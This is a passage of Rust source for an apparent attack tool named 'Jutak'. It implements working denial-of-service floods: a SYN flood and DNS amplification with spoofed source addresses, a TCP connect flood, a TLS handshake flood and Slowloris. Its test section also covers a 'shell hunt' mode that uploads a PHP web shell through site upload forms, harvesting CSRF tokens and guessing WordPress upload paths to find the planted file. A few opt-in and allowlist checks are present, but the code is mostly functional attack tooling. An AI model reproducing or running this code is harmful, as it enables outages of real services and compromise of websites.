    Ok(())
}

fn syn_flood(
    target: Ipv4Addr,
    target_port: u16,
    rate: u32,
    duration: Duration,
    seed: u64,
    metrics: Arc<Metrics>,
) -> Result<(), String> {
    let socket = Socket::new(Domain::IPV4, Type::RAW, Some(Protocol::TCP))
        .map_err(|e| format!("syn raw socket (butuh CAP_NET_RAW/root): {e}"))?;
    socket
        .set_header_included_v4(true)
        .map_err(|e| format!("ip_hdrincl: {e}"))?;
    let mut rng = Rng::new(seed ^ 0x5b1d);
    let started = Instant::now();
    let mut sent = 0u64;
    let dest = SocketAddr::new(IpAddr::V4(target), 0);

    while started.elapsed() < duration {
        let src = random_public_ipv4(&mut rng);
        let src_port = rng.range(1_024, 65_535) as u16;
        let mut tcp = vec![0u8; 20];
        tcp[0..2].copy_from_slice(&src_port.to_be_bytes());
        tcp[2..4].copy_from_slice(&target_port.to_be_bytes());
        tcp[4..8].copy_from_slice(&(rng.next() as u32).to_be_bytes());
        tcp[8..12].copy_from_slice(&0u32.to_be_bytes());
        tcp[12] = 0x50;
        tcp[13] = 0x02; // SYN
        tcp[14..16].copy_from_slice(&64_240u16.to_be_bytes());
        tcp[16..18].copy_from_slice(&0u16.to_be_bytes());
        tcp[18..20].copy_from_slice(&0u16.to_be_bytes());
        let tcp_sum = tcp_checksum(src, target, &tcp);
        tcp[16..18].copy_from_slice(&tcp_sum.to_be_bytes());

        let packet = build_ipv4(src, target, 6, &tcp, rng.next() as u16);
        match socket.send_to(&packet, &socket2::SockAddr::from(dest)) {
            Ok(bytes) => {
                sent += 1;
                metrics.sent.fetch_add(1, Ordering::Relaxed);
                metrics
                    .bytes_sent
                    .fetch_add(bytes as u64, Ordering::Relaxed);
            }
            Err(_) => {
                metrics.errors.fetch_add(1, Ordering::Relaxed);
            }
        }
        pace(started, sent, rate);
    }
    Ok(())
}

#[allow(clippy::too_many_arguments)]
fn dns_amplification(
    target: Ipv4Addr,
    domain: &str,
    resolvers: &[SocketAddr],
    qtype: u16,
    rate: u32,
    duration: Duration,
    seed: u64,
    metrics: Arc<Metrics>,
) -> Result<(), String> {
    if resolvers.is_empty() {
        return Ok(());
    }
    let socket = Socket::new(Domain::IPV4, Type::RAW, Some(Protocol::UDP))
        .map_err(|e| format!("dns raw socket (butuh CAP_NET_RAW/root): {e}"))?;
    socket
        .set_header_included_v4(true)
        .map_err(|e| format!("ip_hdrincl: {e}"))?;
    let mut rng = Rng::new(seed ^ 0xd45);
    let started = Instant::now();
    let mut sent = 0u64;

    while started.elapsed() < duration {
        let resolver = resolvers[rng.range(0, resolvers.len() as u64 - 1) as usize];
        let IpAddr::V4(dst) = resolver.ip() else {
            continue;
        };
        let query = build_dns_query(domain, qtype, rng.next() as u16);
        let src_port = rng.range(1_024, 65_535) as u16;
        let mut udp = vec![0u8; 8];
        udp[0..2].copy_from_slice(&src_port.to_be_bytes());
        udp[2..4].copy_from_slice(&resolver.port().to_be_bytes());
        udp[4..6].copy_from_slice(&((8 + query.len()) as u16).to_be_bytes());
        udp[6..8].copy_from_slice(&0u16.to_be_bytes());
        udp.extend_from_slice(&query);

        let packet = build_ipv4(target, dst, 17, &udp, rng.next() as u16);
        match socket.send_to(&packet, &socket2::SockAddr::from(resolver)) {
            Ok(bytes) => {
                sent += 1;
                metrics.sent.fetch_add(1, Ordering::Relaxed);
                metrics
                    .bytes_sent
                    .fetch_add(bytes as u64, Ordering::Relaxed);
            }
            Err(_) => {
                metrics.errors.fetch_add(1, Ordering::Relaxed);
            }
        }
        pace(started, sent, rate);
    }
    Ok(())
}

fn build_dns_query(domain: &str, qtype: u16, id: u16) -> Vec<u8> {
    let mut out = Vec::with_capacity(64);
    out.extend_from_slice(&id.to_be_bytes());
    out.extend_from_slice(&0x0100u16.to_be_bytes()); // recursion desired
    out.extend_from_slice(&1u16.to_be_bytes());
    out.extend_from_slice(&0u16.to_be_bytes());
    out.extend_from_slice(&0u16.to_be_bytes());
    out.extend_from_slice(&0u16.to_be_bytes());
    for label in domain.trim_end_matches('.').split('.') {
        if label.is_empty() {
            continue;
        }
        let bytes = label.as_bytes();
        if bytes.len() > 63 {
            continue;
        }
        out.push(bytes.len() as u8);
        out.extend_from_slice(bytes);
    }
    out.push(0);
    out.extend_from_slice(&qtype.to_be_bytes());
    out.extend_from_slice(&1u16.to_be_bytes());
    out
}

fn build_ipv4(src: Ipv4Addr, dst: Ipv4Addr, protocol: u8, payload: &[u8], id: u16) -> Vec<u8> {
    let total_len = 20 + payload.len();
    let mut header = vec![0u8; 20];
    header[0] = 0x45;
    header[1] = 0;
    header[2..4].copy_from_slice(&(total_len as u16).to_be_bytes());
    header[4..6].copy_from_slice(&id.to_be_bytes());
    header[6..8].copy_from_slice(&0u16.to_be_bytes());
    header[8] = 64;
    header[9] = protocol;
    header[10..12].copy_from_slice(&0u16.to_be_bytes());
    header[12..16].copy_from_slice(&src.octets());
    header[16..20].copy_from_slice(&dst.octets());
    let sum = checksum(&header);
    header[10..12].copy_from_slice(&sum.to_be_bytes());
    header.extend_from_slice(payload);
    header
}

fn tcp_checksum(src: Ipv4Addr, dst: Ipv4Addr, tcp: &[u8]) -> u16 {
    let mut pseudo = Vec::with_capacity(12 + tcp.len());
    pseudo.extend_from_slice(&src.octets());
    pseudo.extend_from_slice(&dst.octets());
    pseudo.push(0);
    pseudo.push(6);
    pseudo.extend_from_slice(&(tcp.len() as u16).to_be_bytes());
    pseudo.extend_from_slice(tcp);
    checksum(&pseudo)
}

fn checksum(data: &[u8]) -> u16 {
    let mut sum: u32 = 0;
    let mut idx = 0;
    while idx + 1 < data.len() {
        sum += u16::from_be_bytes([data[idx], data[idx + 1]]) as u32;
        idx += 2;
    }
    if idx < data.len() {
        sum += (data[idx] as u32) << 8;
    }
    while (sum >> 16) != 0 {
        sum = (sum & 0xffff) + (sum >> 16);
    }
    !(sum as u16)
}

fn pace(started: Instant, sent: u64, rate: u32) {
    if rate == 0 || !sent.is_multiple_of(16) {
        return;
    }
    let target = Duration::from_secs_f64(sent as f64 / rate as f64);
    if let Some(remaining) = target.checked_sub(started.elapsed()) {
        std::thread::sleep(remaining);
    }
}

fn random_public_ipv4(rng: &mut Rng) -> Ipv4Addr {
    loop {
        let a = rng.range(1, 223) as u8;
        let b = rng.range(0, 255) as u8;
        let c = rng.range(0, 255) as u8;
        let d = rng.range(1, 254) as u8;
        let ip = Ipv4Addr::new(a, b, c, d);
        if !(ip.is_private()
            || ip.is_loopback()
            || ip.is_link_local()
            || ip.is_multicast()
            || ip.is_broadcast())
        {
            return ip;
        }
    }
}

struct Rng {
    state: u64,
}

impl Rng {
    fn new(seed: u64) -> Self {
        let nanos = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .map(|d| d.as_nanos() as u64)
            .unwrap_or(0x9e37_79b9_7f4a_7c15);
        Self {
            state: (seed ^ nanos).max(1),
        }
    }

    fn next(&mut self) -> u64 {
        let mut x = self.state;
        x ^= x >> 12;
        x ^= x << 25;
        x ^= x >> 27;
        self.state = x;
        x.wrapping_mul(0x2545_f491_4f6c_dd1d)
    }

    /// Inclusive range.
    fn range(&mut self, lo: u64, hi: u64) -> u64 {
        if hi <= lo {
            return lo;
        }
        lo + self.next() % (hi - lo + 1)
    }
}

/// Build a rustls client config once and share it between Slowloris and the
/// TLS handshake flood. Both aws-lc-rs and ring are compiled in through the
/// dependency tree, so rustls cannot pick a process-wide default on its own.
fn tls_client_config() -> Result<Arc<tokio_rustls::rustls::ClientConfig>, String> {
    let mut roots = tokio_rustls::rustls::RootCertStore::empty();
    roots.extend(webpki_roots::TLS_SERVER_ROOTS.iter().cloned());
    let provider = tokio_rustls::rustls::crypto::aws_lc_rs::default_provider();
    let config = tokio_rustls::rustls::ClientConfig::builder_with_provider(Arc::new(provider))
        .with_safe_default_protocol_versions()
        .map_err(|e| format!("tls config: {e}"))?
        .with_root_certificates(roots)
        .with_no_client_auth();
    Ok(Arc::new(config))
}

#[allow(clippy::too_many_arguments)]
async fn tcp_connect_flood(
    ip: IpAddr,
    port: u16,
    workers: usize,
    rate: u32,
    timeout: Duration,
    duration: Duration,
    metrics: Arc<Metrics>,
) -> Result<(), String> {
    let deadline = Instant::now() + duration;
    let workers = workers.clamp(1, MAX_WORKERS);
    let per_worker_rate = if rate == 0 {
        0.0
    } else {
        rate as f64 / workers as f64
    };
    let mut handles = Vec::with_capacity(workers);
    for worker in 0..workers {
        let m = metrics.clone();
        handles.push(tokio::spawn(async move {
            let addr = SocketAddr::new(ip, port);
            let mut seq = worker as u64 * 1_000_003;
            while Instant::now() < deadline {
                seq = seq.wrapping_add(1);
                match tokio::time::timeout(timeout, TcpStream::connect(addr)).await {
                    Ok(Ok(mut stream)) => {
                        let request = format!(
                            "GET /?_jutak={seq} HTTP/1.1\r\nHost: {ip}\r\nUser-Agent: JutakConnect/1.0\r\nAccept: */*\r\nConnection: close\r\n\r\n"
                        );
                        if matches!(
                            tokio::time::timeout(timeout, stream.write_all(request.as_bytes())).await,
                            Ok(Ok(()))
                        ) {
                            m.sent.fetch_add(1, Ordering::Relaxed);
                            m.bytes_sent
                                .fetch_add(request.len() as u64, Ordering::Relaxed);
                        } else {
                            m.errors.fetch_add(1, Ordering::Relaxed);
                        }
                        // Drop the stream immediately to churn the accept queue.
                    }
                    _ => {
                        m.errors.fetch_add(1, Ordering::Relaxed);
                    }
                }
                if per_worker_rate > 0.0 {
                    tokio::time::sleep(Duration::from_secs_f64(1.0 / per_worker_rate)).await;
                }
            }
        }));
    }
    for handle in handles {
        let _ = handle.await;
    }
    Ok(())
}

#[allow(clippy::too_many_arguments)]
async fn tls_flood(
    host: &str,
    ip: IpAddr,
    port: u16,
    workers: usize,
    rate: u32,
    timeout: Duration,
    duration: Duration,
    metrics: Arc<Metrics>,
) -> Result<(), String> {
    let config = tls_client_config()?;
    let host = host.to_string();
    let deadline = Instant::now() + duration;
    let workers = workers.clamp(1, MAX_WORKERS);
    let per_worker_rate = if rate == 0 {
        0.0
    } else {
        rate as f64 / workers as f64
    };
    let mut handles = Vec::with_capacity(workers);
    for _ in 0..workers {
        let config = config.clone();
        let host = host.clone();
        let m = metrics.clone();
        handles.push(tokio::spawn(async move {
            let addr = SocketAddr::new(ip, port);
            while Instant::now() < deadline {
                let server_name =
                    match tokio_rustls::rustls::pki_types::ServerName::try_from(host.clone()) {
                        Ok(name) => name,
                        Err(_) => {
                            m.errors.fetch_add(1, Ordering::Relaxed);
                            break;
                        }
                    };
                let tcp = match tokio::time::timeout(timeout, TcpStream::connect(addr)).await {
                    Ok(Ok(stream)) => stream,
                    _ => {
                        m.errors.fetch_add(1, Ordering::Relaxed);
                        if per_worker_rate > 0.0 {
                            tokio::time::sleep(Duration::from_secs_f64(1.0 / per_worker_rate))
                                .await;
                        }
                        continue;
                    }
                };
                let connector = tokio_rustls::TlsConnector::from(config.clone());
                match tokio::time::timeout(timeout, connector.connect(server_name, tcp)).await {
                    Ok(Ok(mut stream)) => {
                        let request = b"GET / HTTP/1.1\r\nConnection: close\r\n\r\n";
                        if matches!(
                            tokio::time::timeout(timeout, stream.write_all(request)).await,
                            Ok(Ok(()))
                        ) {
                            m.sent.fetch_add(1, Ordering::Relaxed);
                            m.bytes_sent
                                .fetch_add(request.len() as u64, Ordering::Relaxed);
                        } else {
                            m.errors.fetch_add(1, Ordering::Relaxed);
                        }
                    }
                    _ => {
                        m.errors.fetch_add(1, Ordering::Relaxed);
                    }
                }
                if per_worker_rate > 0.0 {
                    tokio::time::sleep(Duration::from_secs_f64(1.0 / per_worker_rate)).await;
                }
            }
        }));
    }
    for handle in handles {
        let _ = handle.await;
    }
    Ok(())
}

#[allow(clippy::too_many_arguments)]
async fn slowloris(
    host: &str,
    ip: IpAddr,
    port: u16,
    tls: bool,
    path: &str,
    connections: usize,
    duration: Duration,
    timeout: Duration,
    metrics: Arc<Metrics>,
) -> Result<(), String> {
    let tls_config = if tls {
        Some(tls_client_config()?)
    } else {
        None
    };
    let host = host.to_string();
    let path = path.to_string();
    let deadline = Instant::now() + duration;
    let mut handles = Vec::with_capacity(connections);

    for _ in 0..connections {
        let m = metrics.clone();
        let host = host.clone();
        let path = path.clone();
        let tls_config = tls_config.clone();
        handles.push(tokio::spawn(async move {
            let addr = SocketAddr::new(ip, port);
            let mut retry_delay = Duration::from_millis(500);
            while Instant::now() < deadline {
                let stream = match tokio::time::timeout(timeout, TcpStream::connect(addr)).await {
                    Ok(Ok(stream)) => stream,
                    _ => {
                        m.errors.fetch_add(1, Ordering::Relaxed);
                        tokio::time::sleep(retry_delay.min(Duration::from_secs(2))).await;
                        retry_delay = (retry_delay * 2).min(Duration::from_secs(4));
                        continue;
                    }
                };
                retry_delay = Duration::from_millis(500);
                m.sent.fetch_add(1, Ordering::Relaxed);

                if let Some(config) = tls_config.clone() {
                    let server_name =
                        match tokio_rustls::rustls::pki_types::ServerName::try_from(host.clone()) {
                            Ok(name) => name,
                            Err(_) => {
                                m.errors.fetch_add(1, Ordering::Relaxed);
                                continue;
                            }
                        };
                    let connector = tokio_rustls::TlsConnector::from(config);
                    match tokio::time::timeout(timeout, connector.connect(server_name, stream))
                        .await
                    {
                        Ok(Ok(stream)) => {
                            run_slowloris_stream(stream, &host, &path, deadline, m.clone()).await;
                        }
                        _ => {
                            m.errors.fetch_add(1, Ordering::Relaxed);
                        }
                    }
                } else {
                    run_slowloris_stream(stream, &host, &path, deadline, m.clone()).await;
                }
            }
        }));
    }

    for handle in handles {
        let _ = handle.await;
    }
    Ok(())
}

async fn run_slowloris_stream<S>(
    mut stream: S,
    host: &str,
    path: &str,
    deadline: Instant,
    metrics: Arc<Metrics>,
) where
    S: tokio::io::AsyncWrite + Unpin,
{
    let request = format!(
        "GET {path} HTTP/1.1\r\nHost: {host}\r\nUser-Agent: JutakSlowloris/1.0\r\nAccept: */*\r\n"
    );
    let mut sent_headers = 0u64;
    if stream.write_all(request.as_bytes()).await.is_ok() {
        let _ = stream.flush().await;
        metrics
            .bytes_sent
            .fetch_add(request.len() as u64, Ordering::Relaxed);
    } else {
        metrics.errors.fetch_add(1, Ordering::Relaxed);
        return;
    }

    // Never send the final CRLF: the request stays half-open and keeps a
    // worker busy until the server or our duration gives up.
    while Instant::now() < deadline {
        let remaining = deadline.saturating_duration_since(Instant::now());
        tokio::time::sleep(remaining.min(Duration::from_millis(SLOWLORIS_KEEPALIVE_MS))).await;
        if Instant::now() >= deadline {
            break;
        }
        sent_headers = sent_headers.wrapping_add(1);
        let line = format!("X-Jutak-Keepalive: {sent_headers}\r\n");
        if tokio::time::timeout(Duration::from_secs(5), async {
            stream.write_all(line.as_bytes()).await?;
            stream.flush().await
        })
        .await
        .is_ok()
        {
            metrics
                .bytes_sent
                .fetch_add(line.len() as u64, Ordering::Relaxed);
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn checksum_matches_known_icmp_echo_request() {
        // Header + "abcd" payload computed with the standard internet checksum.
        let mut packet = vec![8u8, 0, 0, 0, 0x12, 0x34, 0, 1];
        packet.extend_from_slice(b"abcd");
        let sum = checksum(&packet);
        packet[2..4].copy_from_slice(&sum.to_be_bytes());
        assert_eq!(checksum(&packet), 0);
    }

    #[test]
    fn dns_query_encodes_labels_and_qtype() {
        let query = build_dns_query("example.com", 255, 0x1234);
        assert_eq!(&query[0..2], &[0x12, 0x34]);
        assert_eq!(&query[2..4], &[0x01, 0x00]);
        assert!(query.windows(8).any(|w| w == b"\x07example"));
        assert_eq!(&query[query.len() - 4..], &[0, 0xff, 0, 1]);
    }

    #[test]
    fn ipv4_header_has_valid_checksum() {
        let packet = build_ipv4(
            Ipv4Addr::new(10, 0, 0, 1),
            Ipv4Addr::new(10, 0, 0, 2),
            6,
            &[0u8; 20],
            7,
        );
        assert_eq!(checksum(&packet[..20]), 0);
        assert_eq!(packet[0], 0x45);
        assert_eq!(packet[9], 6);
    }

    #[test]
    fn rng_range_is_inclusive_and_bounded() {
        let mut rng = Rng::new(42);
        for _ in 0..1_000 {
            let value = rng.range(10, 20);
            assert!((10..=20).contains(&value));
        }
    }

    #[test]
    fn mode_serialization_matches_frontend_contract() {
        let raw = serde_json::to_string(&AttackMode::HttpGetFlood).unwrap();
        assert_eq!(raw, "\"http_get_flood\"");
        let parsed: AttackMode = serde_json::from_str("\"dns_amplification\"").unwrap();
        assert_eq!(parsed, AttackMode::DnsAmplification);
    }

    #[test]
    fn new_modes_serialize() {
        assert_eq!(
            serde_json::to_string(&AttackMode::TcpConnectFlood).unwrap(),
            "\"tcp_connect_flood\""
        );
        assert_eq!(
            serde_json::to_string(&AttackMode::TlsFlood).unwrap(),
            "\"tls_flood\""
        );
        assert_eq!(
            serde_json::to_string(&AttackMode::ShellHunt).unwrap(),
            "\"shell_hunt\""
        );
    }

    #[test]
    fn multipart_body_wraps_file_field() {
        let body = multipart_file_body(
            "upload",
            "shell.php",
            b"<?php ?>",
            "application/octet-stream",
        );
        let text = String::from_utf8(body).unwrap();
        assert!(text.contains("name=\"upload\"; filename=\"shell.php\""));
        assert!(text.contains(MULTIPART_BOUNDARY));
        assert!(text.contains("<?php ?>"));
    }

    #[test]
    fn file_input_name_is_extracted_from_tag() {
        let html = r#"<form action="/handle.php" method="post"><input name="userfile" type="file"></form>"#;
        assert_eq!(extract_file_input_name(html).as_deref(), Some("userfile"));
    }

    #[test]
    fn form_action_is_resolved_against_base() {
        let base = Url::parse("https://example.com/dir/page").unwrap();
        let html = r#"<form action="/upload.php" method="post"></form>"#;
        let action = extract_form_action(html, &base).unwrap();
        assert_eq!(action.as_str(), "https://example.com/upload.php");
    }

    #[test]
    fn uploaded_path_is_found_in_json() {
        let base = Url::parse("https://example.com/").unwrap();
        let body = r#"{"url":"\/uploads\/2026\/jutak_shell.php","ok":true}"#;
        let found = find_uploaded_path(body, "jutak_shell.php", &base).unwrap();
        assert_eq!(
            found.as_str(),
            "https://example.com/uploads/2026/jutak_shell.php"
        );
    }

    #[test]
    fn uploaded_path_handles_absolute_url() {
        let base = Url::parse("https://example.com/").unwrap();
        let body = r#"<a href="https://cdn.example.net/x/jutak_shell.php">ok</a>"#;
        let found = find_uploaded_path(body, "jutak_shell.php", &base).unwrap();
        assert_eq!(found.as_str(), "https://cdn.example.net/x/jutak_shell.php");
    }

    #[test]
    fn hidden_fields_are_collected_for_csrf_capable_uploads() {
        let html = r#"<form action="/upload.php" method="post">
            <input type="hidden" name="csrfToken" value="AbC123">
            <input type='hidden' name='folder' value='media'>
            <input name="photo" type="file">
        </form>"#;
        let fields = extract_hidden_fields(html);
        assert_eq!(fields.len(), 2);
        assert_eq!(fields[0], ("csrfToken".to_string(), "AbC123".to_string()));
        assert_eq!(fields[1], ("folder".to_string(), "media".to_string()));
        assert_eq!(extract_file_input_names(html), vec!["photo".to_string()]);
    }

    #[test]
    fn multipart_body_includes_extra_fields() {
        let body = multipart_file_body_with_fields(
            "file",
            "shell.php",
            b"<?php ?>",
            "image/png",
            &[("csrf_token".to_string(), "abc123".to_string())],
        );
        let text = String::from_utf8(body).unwrap();
        assert!(text.contains("name=\"csrf_token\""));
        assert!(text.contains("abc123"));
        assert!(text.contains("filename=\"shell.php\""));
    }

    #[test]
    fn all_form_actions_are_resolved_and_deduped() {
        let base = Url::parse("https://example.com/dir/page").unwrap();
        let html = r#"
            <form action="/upload.php"></form>
            <form action="https://example.com/upload.php"></form>
            <form action="/api/upload"></form>
        "#;
        let actions = extract_form_actions(html, &base);
        assert_eq!(actions.len(), 2);
        assert_eq!(actions[0].as_str(), "https://example.com/upload.php");
        assert_eq!(actions[1].as_str(), "https://example.com/api/upload");
    }

    #[test]
    fn assault_modes_follow_raw_and_https_flags() {
        let plain = assault_modes(false, false);
        assert!(plain.contains(&AttackMode::HttpGetFlood));
        assert!(!plain.contains(&AttackMode::TlsFlood));
        assert!(!plain.contains(&AttackMode::SynFlood));

        let full = assault_modes(true, true);
        assert!(full.contains(&AttackMode::TlsFlood));
        assert!(full.contains(&AttackMode::SynFlood));
        assert!(full.contains(&AttackMode::DnsAmplification));

        let unprivileged = assault_modes_for(true, false, true);
        assert!(unprivileged.contains(&AttackMode::TlsFlood));
        assert!(!unprivileged.contains(&AttackMode::IcmpFlood));
        assert!(!unprivileged.contains(&AttackMode::SynFlood));
        assert!(!unprivileged.contains(&AttackMode::DnsAmplification));
    }

    #[test]
    fn raw_socket_policy_requires_opt_in_and_allowlist() {
        let ip: IpAddr = "203.0.113.10".parse().unwrap();
        let mut policy = RawSocketPolicy::default();

        assert!(!policy.allows("example.com", ip));

        policy.enabled = true;
        assert!(!policy.allows("example.com", ip));

        policy.allowlist = vec!["example.com".into()];
        assert!(policy.allows("example.com", ip));
        assert!(policy.allows("EXAMPLE.COM.", ip));
        assert!(!policy.allows("other.example", ip));

        policy.allowlist = vec!["*.example.com".into()];
        assert!(policy.allows("example.com", ip));
        assert!(policy.allows("api.example.com", ip));
        assert!(!policy.allows("badexample.com", ip));

        policy.allowlist = vec!["203.0.113.10".into()];
        assert!(policy.allows("anything.test", ip));
    }

    #[test]
    fn assault_hold_modes_include_tls_only_for_https() {
        let http = assault_hold_modes(false);
        assert!(http.contains(&AttackMode::HttpGetFlood));
        assert!(http.contains(&AttackMode::Slowloris));
        assert!(!http.contains(&AttackMode::TlsFlood));

        let https = assault_hold_modes(true);
        assert!(https.contains(&AttackMode::TlsFlood));
    }

    #[test]
    fn assault_options_configure_slowloris_udp_and_dns() {
        let slow = assault_options(AttackMode::Slowloris, 4);
        assert_eq!(slow.connections, Some(8));

        let udp = assault_options(AttackMode::UdpFlood, 32);
        assert_eq!(udp.payload_bytes, Some(1_200));
        assert_eq!(udp.random_ports, Some(true));

        let dns = assault_options(AttackMode::DnsAmplification, 32);
        assert_eq!(dns.qtype, Some(255));
        assert_eq!(dns.resolvers.as_ref().map(Vec::len), Some(4));
    }

    #[tokio::test]
    async fn assault_rejects_invalid_and_loopback_urls() {
        let engine = FloodEngine::new().unwrap();
        let response = engine
            .assault(AttackAssaultRequest {
                url: "http://127.0.0.1:8080/".into(),
                cycles: Some(2),
                stage_ms: Some(1_000),
                concurrency: Some(4),
                timeout_ms: Some(1_000),
                include_raw: false,
                shell_hunt: false,
                hold_ms: Some(0),
                budget_ms: Some(30_000),
            })
            .await;
        assert!(!response.ok);
        assert_eq!(response.status, "invalid");
        assert_eq!(response.cycles_run, 0);
        assert_eq!(response.cycles_requested, 2);
        assert!(response.error.is_some());
    }

    #[test]
    fn shell_directory_candidates_include_wordpress_dates() {
        let base = Url::parse("https://example.com/").unwrap();
        let names = vec!["jutak.php".to_string()];
        let candidates = shell_dir_candidates(&base, &names, true);
        assert!(
            candidates
                .iter()
                .any(|url| url.as_str() == "https://example.com/wp-content/uploads/2026/jutak.php")
        );
        assert!(
            candidates
                .iter()
                .any(|url| url.as_str() == "https://example.com/uploads/jutak.php")
        );
    }
}
